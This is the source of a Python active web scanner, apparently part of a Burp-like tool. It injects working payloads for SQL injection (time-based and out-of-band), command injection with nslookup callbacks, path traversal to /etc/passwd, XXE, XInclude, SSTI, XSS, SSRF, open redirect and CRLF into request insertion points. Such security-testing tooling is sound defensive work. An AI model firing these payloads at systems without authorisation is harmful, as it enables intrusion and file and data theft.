"""Active scanner (Burp "active scan"): sends attack payloads into every insertion
point of a request and reports confirmed behaviour as issues.

Insertion points: query parameters, body parameters (urlencoded, JSON top level,
multipart), cookies, the Referer / User-Agent headers and the last path segment —
plus *nested* data inside parameter/cookie values (URL-encoded, base64, JSON,
':' or '|' separated parts, up to three layers deep), re-encoded around the payload.

Checks (each stops at the first confirmed finding for that insertion point):
  * SQL injection — error-based, boolean-based (two independent true/false pairs
    against a stable baseline), time-based (confirmed twice, with a fast control),
    out-of-band (Oracle/MSSQL/PostgreSQL/MySQL payloads) when an OAST session runs.
  * Reflected XSS — a canary finds the reflection, the context (HTML text,
    attribute, script) decides the probe, the probe must come back unencoded.
  * Server-side template injection — ``A*B`` in several template syntaxes, the
    product must appear (and not be in the baseline).
  * OS command injection — output (shell arithmetic), time (sleep / ping), OAST.
  * Path traversal / file read — classic, absolute, stripped, URL/double-encoded,
    null-byte and prefix-preserving variants; /etc/passwd or win.ini must appear.
  * XXE (XML bodies) and XInclude (any parameter) — file read or OAST.
  * SSRF / external interaction — OAST URLs in URL-like parameters and headers.
  * Open redirect and CRLF / header injection.

Only scope-allowed hosts are contacted (the same gate as every other tool). The
attack request/response behind each finding is stored in History as ``scanner``
and linked from the issue.
"""
from __future__ import annotations

import asyncio
import base64
import binascii
import difflib
import json
import random
import re
import string
import time
from dataclasses import dataclass, field
from typing import Any, Awaitable, Callable, Optional
from urllib.parse import parse_qsl, quote, unquote, urlsplit, urlunsplit

import httpx

from blackwall import passive

# -- issue catalog (merged into the shared Issues catalog) --------------------------
passive.CATALOG.update({
    "sqli": {"sev": "high", "name": ("SQL enjeksiyonu", "SQL injection"),
        "desc": ("Parametre SQL sorgusuna kaçışsız giriyor; veritabanı okunabilir veya değiştirilebilir.",
                 "The parameter reaches an SQL query unescaped; the database can be read or changed."),
        "fix": ("Parametreli sorgu (prepared statement) kullanın.", "Use parameterised queries (prepared statements).")},
    "xss": {"sev": "high", "name": ("Yansıyan XSS (doğrulandı)", "Cross-site scripting (reflected)"),
        "desc": ("Gönderilen HTML/JS karakterleri yanıtta kodlanmadan dönüyor; tarayıcıda script çalıştırılabilir.",
                 "Injected HTML/JS characters come back unencoded, so script can run in the victim's browser."),
        "fix": ("Çıktıyı bağlamına göre kodlayın ve CSP ekleyin.", "Encode output for its context and add a CSP.")},
    "ssti": {"sev": "high", "name": ("Sunucu taraflı şablon enjeksiyonu", "Server-side template injection"),
        "desc": ("Şablon ifadesi sunucuda değerlendiriliyor; çoğu motorda kod çalıştırmaya varır.",
                 "A template expression is evaluated on the server; in most engines this leads to code execution."),
        "fix": ("Kullanıcı girdisini şablon olarak işlemeyin, yalnız veri olarak geçin.", "Never render user input as a template; pass it as data.")},
    "cmdi": {"sev": "high", "name": ("İşletim sistemi komut enjeksiyonu", "OS command injection"),
        "desc": ("Parametre bir kabuk komutuna giriyor; sunucuda komut çalıştırılabilir.",
                 "The parameter reaches a shell command; arbitrary commands can run on the server."),
        "fix": ("Kabuk çağırmayın; argümanları ayrı geçin ve girdiyi izin listesiyle doğrulayın.",
                "Avoid the shell; pass arguments separately and validate input against an allow-list.")},
    "path-traversal": {"sev": "high", "name": ("Path traversal / dosya okuma", "Path traversal"),
        "desc": ("Parametreyle sunucudaki rastgele dosyalar okunabiliyor.", "Arbitrary files on the server can be read through the parameter."),
        "fix": ("Dosya adını izin listesiyle eşleyin, yolu kanonikleştirip temel dizin içinde olduğunu doğrulayın.",
                "Map file names via an allow-list; canonicalise the path and verify it stays in the base directory.")},
    "xxe": {"sev": "high", "name": ("XML dış varlık (XXE) enjeksiyonu", "XML external entity injection"),
        "desc": ("XML ayrıştırıcı dış varlıkları çözüyor; dosya okuma ve SSRF mümkün.",
                 "The XML parser resolves external entities: file read and SSRF are possible."),
        "fix": ("Ayrıştırıcıda DTD ve dış varlıkları kapatın.", "Disable DTDs and external entities in the parser.")},
    "xinclude": {"sev": "high", "name": ("XInclude enjeksiyonu", "XInclude injection"),
        "desc": ("Parametre sunucu tarafında bir XML belgesine giriyor ve XInclude işleniyor.",
                 "The parameter is placed into a server-side XML document and XInclude is processed."),
        "fix": ("XInclude işlemeyi kapatın, girdiyi XML'e eklemeden önce kodlayın.", "Disable XInclude and encode input before embedding it in XML.")},
    "ssrf": {"sev": "high", "name": ("SSRF / dış servis etkileşimi", "SSRF / external service interaction"),
        "desc": ("Sunucu, enjekte edilen alan adına DNS/HTTP isteği yaptı (OAST).",
                 "The server made a DNS/HTTP request to the injected domain (OAST)."),
        "fix": ("Sunucu taraflı istek hedeflerini izin listesine göre doğrulayın, iç ağa erişimi engelleyin.",
                "Validate server-side request targets against an allow-list and block internal destinations.")},
    "oob-interaction": {"sev": "high", "name": ("Bant dışı etkileşim (OAST)", "Out-of-band interaction (OAST)"),
        "desc": ("Enjekte edilen payload sunucunun dış bir alan adına bağlanmasına yol açtı; kör enjeksiyon kanıtı.",
                 "An injected payload made the server contact an external domain: evidence of blind injection."),
        "fix": ("Ayrıntıda belirtilen kontrol türüne göre düzeltin.", "Fix according to the check named in the detail.")},
    "open-redirect-active": {"sev": "medium", "name": ("Açık yönlendirme (doğrulandı)", "Open redirection (confirmed)"),
        "desc": ("Parametre, yanıtı dış bir alan adına yönlendiriyor.", "The parameter redirects the response to an external domain."),
        "fix": ("Yönlendirme hedefini izin listesine göre doğrulayın.", "Validate redirect targets against an allow-list.")},
    "crlf": {"sev": "medium", "name": ("CRLF / header enjeksiyonu", "HTTP response header injection"),
        "desc": ("Parametredeki CRLF yanıta yeni header ekliyor (response splitting, cookie set).",
                 "CRLF in the parameter adds new response headers (response splitting, setting cookies)."),
        "fix": ("Header değerlerinden CR/LF karakterlerini temizleyin.", "Strip CR/LF from header values.")},
})

CHECKS = ("sqli", "xss", "ssti", "cmdi", "traversal", "xxe", "ssrf", "redirect", "crlf")
IP_KINDS = ("query", "body", "cookie", "header", "path", "nested")
URLISH_NAMES = re.compile(r"(?i)(url|uri|link|href|src|dest|redirect|redir|next|return|goto|target|feed|host|"
                          r"site|domain|callback|webhook|image|img|path|file|stockapi|api)")
FILEISH_NAMES = re.compile(r"(?i)(file|filename|path|doc|document|page|template|include|img|image|name|folder|dir|load)")
PASSWD = re.compile(r"root:[^:\n]*:0:0:")
WININI = re.compile(r"(?i)\[fonts\]|; for 16-bit app support")


def _rand(n: int = 8) -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


# -- request model + insertion points -------------------------------------------------
@dataclass
class Base:
    method: str
    url: str
    headers: list[tuple[str, str]]
    body: bytes

    @property
    def ctype(self) -> str:
        return next((v.lower() for k, v in self.headers if k.lower() == "content-type"), "")


@dataclass
class InsertionPoint:
    kind: str           # query | body | json | multipart | cookie | header | path | xml
    name: str
    value: str
    index: int = 0      # position among same-kind points
    # Nested data inside the value (outermost first): ("url",), ("b64", urlsafe, padded),
    # ("json", key), ("split", sep, i). `value` is then the innermost piece and
    # `outer` the whole value of the parameter/cookie it lives in.
    layers: tuple = ()
    outer: str = ""

    @property
    def label(self) -> str:
        if not self.layers:
            return f"{self.kind}:{self.name}"
        return f"{self.kind}:{self.name} [{' → '.join(_layer_label(l) for l in self.layers)}]"


# -- nested data (Burp: "scan nested insertion points") ---------------------------------
NESTED_MAX_DEPTH = 3
NESTED_MAX_POINTS = 12          # per parameter
_B64 = re.compile(r"^[A-Za-z0-9+/_-]{8,}={0,2}$")


def _layer_label(layer: tuple) -> str:
    if layer[0] == "split":
        return f"split {layer[1]!r} #{layer[2]}"
    if layer[0] == "json":
        return f"json {layer[1]}"
    return layer[0]


def _b64_decode(v: str) -> Optional[tuple[str, bool, bool]]:
    """Decoded text if ``v`` looks like base64 of readable text: (text, urlsafe, padded)."""
    if not _B64.match(v) or v.isdigit() or v.isalpha():
        return None
    urlsafe = "-" in v or "_" in v
    try:
        raw = (base64.urlsafe_b64decode if urlsafe else base64.b64decode)(v + "=" * (-len(v) % 4))
        text = raw.decode("utf-8")
    except (binascii.Error, ValueError, UnicodeDecodeError):
        return None
    if not text or any(ord(ch) < 0x20 and ch not in "\t\r\n" for ch in text):
        return None
    return text, urlsafe, v.endswith("=")


def _nested(value: str, layers: tuple, depth: int, out: list[tuple[tuple, str]]) -> None:
    """Collect (layers, piece) for every piece of nested data inside ``value``."""
    if depth >= NESTED_MAX_DEPTH or len(value) > 4000 or len(out) >= NESTED_MAX_POINTS:
        return
    if re.search(r"%[0-9A-Fa-f]{2}", value):
        dec = unquote(value)
        if dec != value:
            _nested(dec, layers + (("url",),), depth + 1, out)
            return
    s = value.strip()
    if s.startswith("{"):
        try:
            obj = json.loads(s)
        except ValueError:
            obj = None
        if isinstance(obj, dict):
            for k, v in obj.items():
                if isinstance(v, (str, int, float)) and not isinstance(v, bool):
                    out.append((layers + (("json", k),), str(v)))
                    if isinstance(v, str):
                        _nested(v, layers + (("json", k),), depth + 1, out)
            return
    b = _b64_decode(value)
    if b:
        text, urlsafe, padded = b
        lay = layers + (("b64", urlsafe, padded),)
        out.append((lay, text))
        _nested(text, lay, depth + 1, out)
        return
    if "://" not in value:
        for sep in (":", "|"):
            parts = value.split(sep)
            if 1 < len(parts) <= 8 and all(parts):
                for i, part in enumerate(parts):
                    out.append((layers + (("split", sep, i),), part))
                    _nested(part, layers + (("split", sep, i),), depth + 1, out)
                return


def _wrap(outer: str, layers: tuple, payload: str) -> str:
    """Put ``payload`` at the innermost layer of ``outer`` and re-encode outwards."""
    if not layers:
        return payload
    step, rest = layers[0], layers[1:]
    if step[0] == "url":
        return quote(_wrap(unquote(outer), rest, payload), safe="")
    if step[0] == "b64":
        _, urlsafe, padded = step
        text = _b64_decode(outer)[0]
        enc = (base64.urlsafe_b64encode if urlsafe else base64.b64encode)(
            _wrap(text, rest, payload).encode("utf-8")).decode("ascii")
        return enc if padded else enc.rstrip("=")
    if step[0] == "json":
        obj = json.loads(outer)
        compact = ", " not in outer and ": " not in outer
        obj[step[1]] = _wrap(str(obj[step[1]]), rest, payload)
        return json.dumps(obj, separators=(",", ":") if compact else (", ", ": "))
    if step[0] == "split":
        parts = outer.split(step[1])
        parts[step[2]] = _wrap(parts[step[2]], rest, payload)
        return step[1].join(parts)
    raise ValueError(f"unknown layer {step!r}")


def nested_points(ip: "InsertionPoint") -> list["InsertionPoint"]:
    found: list[tuple[tuple, str]] = []
    _nested(ip.value, (), 0, found)
    return [InsertionPoint(ip.kind, ip.name, piece, ip.index, layers=lay, outer=ip.value)
            for lay, piece in found[:NESTED_MAX_POINTS]]


def _enc(s: str) -> str:
    return quote(s, safe="")


def insertion_points(base: Base, kinds: tuple[str, ...] = IP_KINDS) -> list[InsertionPoint]:
    out: list[InsertionPoint] = []
    sp = urlsplit(base.url)
    if "query" in kinds:
        for i, (k, v) in enumerate(parse_qsl(sp.query, keep_blank_values=True)):
            out.append(InsertionPoint("query", k, v, i))
    if "body" in kinds and base.body:
        ct = base.ctype
        if "json" in ct:
            try:
                obj = json.loads(base.body)
                if isinstance(obj, dict):
                    for k, v in obj.items():
                        if isinstance(v, (str, int, float)) and not isinstance(v, bool):
                            out.append(InsertionPoint("json", k, str(v)))
            except ValueError:
                pass
        elif "multipart/form-data" in ct:
            try:
                text = base.body.decode("utf-8")
                for m in re.finditer(r'name="([^"]+)"(?![^\r\n]*filename=)[^\r\n]*\r?\n(?:[^\r\n]+\r?\n)*\r?\n([^\r\n]*)', text):
                    out.append(InsertionPoint("multipart", m.group(1), m.group(2)))
            except UnicodeDecodeError:
                pass
        elif "xml" in ct or base.body.lstrip()[:5] in (b"<?xml", b"<"):
            out.append(InsertionPoint("xml", "(body)", ""))
        else:
            try:
                for i, (k, v) in enumerate(parse_qsl(base.body.decode("utf-8"), keep_blank_values=True)):
                    out.append(InsertionPoint("body", k, v, i))
            except UnicodeDecodeError:
                pass
    if "cookie" in kinds:
        for k, v in base.headers:
            if k.lower() == "cookie":
                for i, part in enumerate(v.split(";")):
                    n, sep, val = part.strip().partition("=")
                    if sep and n:
                        out.append(InsertionPoint("cookie", n, val, i))
    if "header" in kinds:
        present = {k.lower(): v for k, v in base.headers}
        out.append(InsertionPoint("header", "Referer", present.get("referer", f"{sp.scheme}://{sp.netloc}/")))
        out.append(InsertionPoint("header", "User-Agent", present.get("user-agent", "Mozilla/5.0")))
    if "path" in kinds:
        seg = sp.path.rsplit("/", 1)[-1]
        if seg:
            out.append(InsertionPoint("path", "(last segment)", seg))
    if "nested" in kinds:
        out += [n for ip in list(out) if ip.kind in ("query", "body", "json", "cookie", "multipart")
                for n in nested_points(ip)]
    return out


def build(base: Base, ip: InsertionPoint, value: str, raw: bool = False) -> tuple[str, list, bytes]:
    """Request with ``ip`` set to ``value`` (URL-encoded unless ``raw``)."""
    if ip.layers:
        # Nested point: rebuild the whole parameter value around the payload.
        value = _wrap(ip.outer, ip.layers, value)
        ip = InsertionPoint(ip.kind, ip.name, ip.outer, ip.index)
    url, headers, body = base.url, list(base.headers), base.body
    if ip.kind in ("query", "body"):
        src = urlsplit(url).query if ip.kind == "query" else body.decode("utf-8", "replace")
        parts = src.split("&")
        n = -1
        for i, p in enumerate(parts):
            if p == "" and src == "":
                continue
            n += 1
            if n == ip.index:
                k = p.split("=", 1)[0]
                parts[i] = f"{k}={value if raw else _enc(value)}"
                break
        new = "&".join(parts)
        if ip.kind == "query":
            sp = urlsplit(url)
            url = urlunsplit((sp.scheme, sp.netloc, sp.path, new, sp.fragment))
        else:
            body = new.encode("utf-8")
    elif ip.kind == "json":
        obj = json.loads(body)
        obj[ip.name] = value
        body = json.dumps(obj).encode("utf-8")
    elif ip.kind == "multipart":
        text = body.decode("utf-8")
        text = re.sub(r'(name="' + re.escape(ip.name) + r'"(?![^\r\n]*filename=)[^\r\n]*\r?\n(?:[^\r\n]+\r?\n)*\r?\n)[^\r\n]*',
                      lambda m: m.group(1) + value, text, count=1)
        body = text.encode("utf-8")
    elif ip.kind == "cookie":
        new = []
        for k, v in headers:
            if k.lower() == "cookie":
                parts = [p.strip() for p in v.split(";")]
                for i, p in enumerate(parts):
                    if i == ip.index:
                        # Cookies are not URL-decoded by servers: send the payload as is,
                        # only ';' (cookie separator) and line breaks are neutralised.
                        safe = value.replace(";", "%3B").replace("\r", "").replace("\n", "")
                        parts[i] = f"{ip.name}={value if raw else safe}"
                v = "; ".join(parts)
            new.append((k, v))
        headers = new
    elif ip.kind == "header":
        headers = [(k, v) for k, v in headers if k.lower() != ip.name.lower()] + [(ip.name, value.replace("\r", "").replace("\n", ""))]
    elif ip.kind == "path":
        sp = urlsplit(url)
        head = sp.path.rsplit("/", 1)[0]
        url = urlunsplit((sp.scheme, sp.netloc, head + "/" + (value if raw else _enc(value)), sp.query, sp.fragment))
    elif ip.kind == "xml":
        body = value.encode("utf-8")
    return url, headers, body


# -- responses ---------------------------------------------------------------------------
@dataclass
class Resp:
    status: Optional[int]
    text: str
    headers: list[tuple[str, str]]
    elapsed: float
    error: Optional[str] = None
    req: Optional[httpx.Request] = None
    raw: Optional[httpx.Response] = field(default=None, repr=False)

    def header(self, name: str) -> str:
        n = name.lower()
        return next((v for k, v in self.headers if k.lower() == n), "")


def similar(a: Resp, b: Resp) -> bool:
    if a.status != b.status:
        return False
    x, y = a.text[:8000], b.text[:8000]
    if x == y:
        return True
    la, lb = len(a.text), len(b.text)
    if max(la, lb) and abs(la - lb) / max(la, lb) > 0.05:
        return False
    return difflib.SequenceMatcher(None, x, y, autojunk=False).ratio() > 0.97


# -- the scan context --------------------------------------------------------------------
@dataclass
class Ctx:
    base: Base
    send: Callable[[str, list, bytes], Awaitable[Resp]]
    report: Callable[..., None]
    oast_new: Callable[[str], Optional[str]]
    baseline: Resp
    stable: bool
    sleep_s: int = 5
    time_checks: bool = True

    async def attack(self, ip: InsertionPoint, value: str, raw: bool = False) -> Resp:
        url, headers, body = build(self.base, ip, value, raw)
        return await self.send(url, headers, body)


def _snippet(text: str, needle: str, pad: int = 80) -> str:
    i = text.find(needle)
    if i < 0:
        return ""
    return text[max(0, i - pad): i + len(needle) + pad]


# -- checks -------------------------------------------------------------------------------
async def check_sqli(c: Ctx, ip: InsertionPoint) -> None:
    base_err = passive.SQL_ERRORS.search(c.baseline.text)
    for q in ("'", '"', "\\"):
        r = await c.attack(ip, ip.value + q)
        m = passive.SQL_ERRORS.search(r.text)
        if m and not base_err:
            c.report("sqli", ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
            return
    # boolean-based (needs a stable page)
    if c.stable:
        pairs_str = [("' AND '1'='1", "' AND '1'='2"), ("' AND 'bw'='bw", "' AND 'bw'='wb")]
        pairs_num = [(" AND 1=1", " AND 1=2"), (" AND 7>3", " AND 7<3")]
        for pairs in ([pairs_str, pairs_num] if ip.value.lstrip("-").isdigit() else [pairs_str]):
            confirmed = 0
            for t, f in pairs:
                rt = await c.attack(ip, ip.value + t)
                rf = await c.attack(ip, ip.value + f)
                if similar(rt, c.baseline) and not similar(rf, c.baseline):
                    confirmed += 1
                    last = (t, f, rt, rf)
                else:
                    break
            if confirmed == len(pairs):
                t, f, rt, rf = last
                c.report("sqli", ip, ip.value + t,
                         f"boolean-based: '{t}' → same as baseline ({rt.status}, {len(rt.text)} B); "
                         f"'{f}' → different ({rf.status}, {len(rf.text)} B)", rf, "firm")
                return
    # time-based
    if c.time_checks:
        s = c.sleep_s
        payloads = [f"'||pg_sleep({s})--", f"' AND SLEEP({s})-- -", f"'; WAITFOR DELAY '0:0:{s}'--",
                    f"'||dbms_pipe.receive_message(('a'),{s})--", f"' AND (SELECT {s} FROM (SELECT SLEEP({s}))x)-- -"]
        if ip.value.lstrip("-").isdigit():
            payloads += [f" AND SLEEP({s})", f";SELECT pg_sleep({s})--"]
        for p in payloads:
            if await _timed(c, ip, ip.value + p, ip.value + p.replace(str(s), "0")):
                r = await c.attack(ip, ip.value + p)
                c.report("sqli", ip, ip.value + p, f"time-based: response delayed ≈{r.elapsed:.1f}s for sleep {s}s "
                         f"(baseline {c.baseline.elapsed:.1f}s, confirmed twice, 0s control fast)", r, "firm")
                return
    # out-of-band
    dom = c.oast_new(f"sqli {ip.label}")
    if dom:
        for p in (f"'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE root [ <!ENTITY % r SYSTEM \"http://{dom}/\"> %r;]>'),'/l') FROM dual)--",
                  f"';exec master..xp_dirtree '//{dom}/a'--",
                  f"';copy (select '') to program 'nslookup {dom}'--",
                  f"' AND LOAD_FILE('\\\\\\\\{dom}\\\\a')-- -"):
            await c.attack(ip, ip.value + p)


async def _timed(c: Ctx, ip: InsertionPoint, payload: str, control: str) -> bool:
    """Delay seen twice and the 0-second control is fast → time-based hit."""
    need = c.baseline.elapsed + c.sleep_s * 0.85
    r1 = await c.attack(ip, payload)
    if r1.error or r1.elapsed < need:
        return False
    r0 = await c.attack(ip, control)
    if r0.elapsed >= need:
        return False
    r2 = await c.attack(ip, payload)
    return not r2.error and r2.elapsed >= need


def _xss_contexts(text: str, canary: str) -> list[str]:
    ctxs = []
    for m in re.finditer(re.escape(canary), text):
        i = m.start()
        before = text[:i]
        lt, gt = before.rfind("<"), before.rfind(">")
        script_open = before.lower().rfind("<script")
        script_close = before.lower().rfind("</script")
        if script_open > script_close:
            ctxs.append("script")
        elif lt > gt:
            tag = before[lt:]
            q = re.search(r"=\s*([\"']?)[^\"'=]*$", tag)
            ctxs.append({"\"": "attr-dq", "'": "attr-sq"}.get(q.group(1) if q else "", "attr-unquoted"))
        else:
            ctxs.append("html")
    return ctxs


async def check_xss(c: Ctx, ip: InsertionPoint) -> None:
    canary = "bw" + _rand(8)
    r = await c.attack(ip, ip.value + canary)
    if canary not in r.text:
        return
    probes = {
        "html": ["<bwx{c}>", "<bwx{c}"],
        "attr-dq": ['"bwx{c}=1', '">bwx{c}'],
        "attr-sq": ["'bwx{c}=1", "'>bwx{c}"],
        "attr-unquoted": [" bwx{c}=1", ">bwx{c}"],
        "script": ["'-bwx{c}-'", '"-bwx{c}-"', "</script><bwx{c}>"],
    }
    for ctx in dict.fromkeys(_xss_contexts(r.text, canary)):
        for probe in probes[ctx]:
            tag = probe.format(c=_rand(5))
            rr = await c.attack(ip, ip.value + canary + tag)
            if canary + tag in rr.text:
                if ctx == "script" and "\\" + tag[0] in rr.text:
                    continue
                c.report("xss", ip, ip.value + canary + tag,
                         f"context: {ctx}; probe returned unencoded: {_snippet(rr.text, canary + tag, 60)}", rr, "firm")
                return


async def check_ssti(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod in c.baseline.text:
        return
    for tpl in ("{{%d*%d}}", "${%d*%d}", "<%%= %d*%d %%>", "#{%d*%d}", "*{%d*%d}", "${{%d*%d}}",
                "}}{{%d*%d}}", "{%%print(%d*%d)%%}", "@(%d*%d)"):
        p = tpl % (a, b)
        for val in (ip.value + p, p):
            r = await c.attack(ip, val)
            if prod in r.text:
                c.report("ssti", ip, val, f"'{p}' evaluated to {prod}: {_snippet(r.text, prod, 60)}", r, "firm")
                return


async def check_cmdi(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod not in c.baseline.text:
        for sep in (";", "|", "||", "&&", "&", "\n"):
            p = f"{sep}echo $(({a}*{b})){sep if sep != chr(10) else ''}"
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"shell arithmetic {a}*{b} = {prod} returned: {_snippet(r.text, prod, 60)}", r, "firm")
                return
        for p in (f"$(echo $(({a}*{b})))", f"`echo $(({a}*{b}))`", f"&set /a {a}*{b}&"):
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"{a}*{b} = {prod} returned", r, "firm")
                return
    if c.time_checks:
        s = c.sleep_s
        for p in (f"||ping -c {s + 1} 127.0.0.1||", f";sleep {s};", f"|sleep {s}", f"$(sleep {s})", f"`sleep {s}`",
                  f"&& sleep {s} &&", f"& ping -n {s + 1} 127.0.0.1 &"):
            ctl = p.replace(f"-c {s + 1}", "-c 1").replace(f"-n {s + 1}", "-n 1").replace(f"sleep {s}", "sleep 0")
            if await _timed(c, ip, ip.value + p, ip.value + ctl):
                r = await c.attack(ip, ip.value + p)
                c.report("cmdi", ip, ip.value + p, f"time-based: ≈{r.elapsed:.1f}s delay for {s}s "
                         f"(confirmed twice, fast control)", r, "firm")
                return
    dom = c.oast_new(f"cmdi {ip.label}")
    if dom:
        for p in (f"||nslookup {dom}||", f";nslookup {dom};", f"$(nslookup {dom})", f"`nslookup {dom}`", f"&nslookup {dom}&"):
            await c.attack(ip, ip.value + p)


async def check_traversal(c: Ctx, ip: InsertionPoint) -> None:
    if PASSWD.search(c.baseline.text) or WININI.search(c.baseline.text):
        return
    d = "../" * 8
    payloads: list[tuple[str, bool]] = [
        (d + "etc/passwd", False), ("/etc/passwd", False), ("....//" * 8 + "etc/passwd", False),
        ("..%2f" * 8 + "etc%2fpasswd", True), ("..%252f" * 8 + "etc%252fpasswd", True),
        (d + "etc/passwd%00.png", True), (d + "etc/passwd\x00.png", False),
        ("..\\" * 8 + "windows\\win.ini", False),
    ]
    if "/" in ip.value:   # prefix-preserving: /var/www/images/../../../etc/passwd
        payloads.append((ip.value.rsplit("/", 1)[0] + "/" + d + "etc/passwd", False))
    for p, raw in payloads:
        r = await c.attack(ip, p, raw=raw)
        m = PASSWD.search(r.text) or WININI.search(r.text)
        if m:
            c.report("path-traversal", ip, p, f"file content returned: {_snippet(r.text, m.group(0), 40)}", r, "firm")
            return


async def check_xml(c: Ctx, ip: InsertionPoint) -> None:
    """XXE on XML bodies (ip.kind == 'xml')."""
    body = c.base.body.decode("utf-8", "replace")
    decl = re.match(r"\s*<\?xml[^>]*\?>", body)
    prolog, rest = (decl.group(0), body[decl.end():]) if decl else ("", body)
    nodes = list(re.finditer(r">([^<>\s][^<>]*)<", rest))[:6]
    dom = c.oast_new("xxe (body)")
    for m in nodes:
        for system, kind in (("file:///etc/passwd", "file"),) + (((f"http://{dom}/", "oast"),) if dom else ()):
            doc = prolog + f'<!DOCTYPE bw [<!ENTITY bwx SYSTEM "{system}">]>' + rest[:m.start(1)] + "&bwx;" + rest[m.end(1):]
            r = await c.attack(ip, doc, raw=True)
            if kind == "file":
                hit = PASSWD.search(r.text)
                if hit:
                    c.report("xxe", ip, doc[:300], f"external entity read /etc/passwd: {_snippet(r.text, hit.group(0), 40)}", r, "firm")
                    return


async def check_xinclude(c: Ctx, ip: InsertionPoint) -> None:
    p = '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>'
    r = await c.attack(ip, p)
    m = PASSWD.search(r.text)
    if m and not PASSWD.search(c.baseline.text):
        c.report("xinclude", ip, p, f"XInclude read /etc/passwd: {_snippet(r.text, m.group(0), 40)}", r, "firm")


async def check_ssrf(c: Ctx, ip: InsertionPoint) -> None:
    urlish = ip.kind == "header" or URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//", ip.value)
    if not urlish:
        return
    dom = c.oast_new(f"ssrf {ip.label}")
    if dom:
        await c.attack(ip, f"http://{dom}/")
        if ip.kind != "header":
            await c.attack(ip, dom)


async def check_redirect(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind == "header":
        return
    if not (URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//|^/", ip.value)):
        return
    for p in ("https://bw-redirect.example/", "//bw-redirect.example/", "/\\bw-redirect.example/"):
        r = await c.attack(ip, p)
        loc = r.header("location")
        if r.status and 300 <= r.status < 400 and re.match(r"(?i)^(https?:)?[/\\]{2}bw-redirect\.example", loc):
            c.report("open-redirect-active", ip, p, f"Location: {loc}", r, "firm")
            return


async def check_crlf(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind in ("header", "json", "xml"):
        return
    name = "X-Bw-" + _rand(5)
    for p in (f"%0d%0a{name}:%20injected", f"%0a{name}:%20injected", f"%E5%98%8A%E5%98%8D{name}:%20injected"):
        r = await c.attack(ip, _enc(ip.value) + p, raw=True)
        if r.header(name) == "injected":
            c.report("crlf", ip, ip.value + p, f"response header injected: {name}: injected", r, "firm")
            return


CHECK_FUNCS = {
    "sqli": check_sqli, "xss": check_xss, "ssti": check_ssti, "cmdi": check_cmdi,
    "traversal": check_traversal, "ssrf": check_ssrf, "redirect": check_redirect, "crlf": check_crlf,
}


# -- the scan job ---------------------------------------------------------------------------
async def scan_request(job: dict, base: Base, send, report, oast_new) -> None:
    """Scan one base request: baseline, then each insertion point through the checks."""
    b1 = await send(base.url, base.headers, base.body)
    if b1.error:
        job["log"].append(f"baseline failed for {base.url}: {b1.error}")
        return
    b2 = await send(base.url, base.headers, base.body)
    ctx = Ctx(base=base, send=send, report=report, oast_new=oast_new, baseline=b1,
              stable=similar(b1, b2), sleep_s=job["sleep_s"], time_checks=job["time_checks"])
    if not ctx.stable:
        job["log"].append(f"unstable response (boolean checks skipped): {base.url}")
    points = insertion_points(base, tuple(job["insertion_points"]))
    job["points_total"] += len(points)
    sem = asyncio.Semaphore(job["concurrency"])

    async def one(ip: InsertionPoint) -> None:
        async with sem:
            if job["state"] != "running":
                return
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label}"
            try:
                if ip.kind == "xml":
                    if "xxe" in job["checks"]:
                        await check_xml(ctx, ip)
                else:
                    for name in job["checks"]:
                        if job["state"] != "running":
                            return
                        if name == "xxe":
                            if ip.kind not in ("header", "cookie"):
                                await check_xinclude(ctx, ip)
                            continue
                        if name == "traversal" and ip.kind == "header":
                            continue
                        await CHECK_FUNCS[name](ctx, ip)
                await _run_plugins(job, ctx, ip, report)
            except Exception as exc:  # noqa: BLE001 — one point failing must not stop the scan
                job["log"].append(f"{ip.label}: {type(exc).__name__}: {exc}")
            finally:
                job["points_done"] += 1

    await asyncio.gather(*(one(ip) for ip in points))


class _PluginPoint:
    """plugin_api.ScanPoint for one insertion point (see plugin_api.py)."""

    def __init__(self, ctx: "Ctx", ip: InsertionPoint, plugin, report) -> None:
        self._ctx, self._ip, self._plugin, self._report = ctx, ip, plugin, report
        self.kind, self.name, self.value = ip.kind, ip.name, ip.value
        self.url = ctx.base.url
        self.baseline = ctx.baseline

    async def send(self, value: str, raw: bool = False) -> Resp:
        return await self._ctx.attack(self._ip, value, raw)

    def report(self, issue, resp: Optional[Resp] = None) -> None:
        from blackwall import plugins
        t = plugins.register_issue_type(self._plugin, issue)
        self._report(t, self._ip, issue.detail or "", issue.evidence or "", resp, issue.confidence or "firm")


async def _run_plugins(job: dict, ctx: "Ctx", ip: InsertionPoint, report) -> None:
    from blackwall import plugins
    for p in plugins.active_plugins():
        if job["state"] != "running":
            return
        try:
            await p.active_check(_PluginPoint(ctx, ip, p, report))
        except Exception as exc:  # noqa: BLE001 — a plugin must not stop the scan
            plugins._fail(p, "active_check", exc)
        plugins._flush_logs(p)


def request_key(method: str, url: str, body: bytes, ctype: str) -> str:
    """Same endpoint + same parameter names = same scan target."""
    sp = urlsplit(url)
    names = sorted(k for k, _ in parse_qsl(sp.query, keep_blank_values=True))
    if body and "x-www-form-urlencoded" in ctype:
        names += sorted(k for k, _ in parse_qsl(body.decode("utf-8", "replace"), keep_blank_values=True))
    return f"{method.upper()} {sp.hostname}{sp.path}?{'&'.join(names)}"
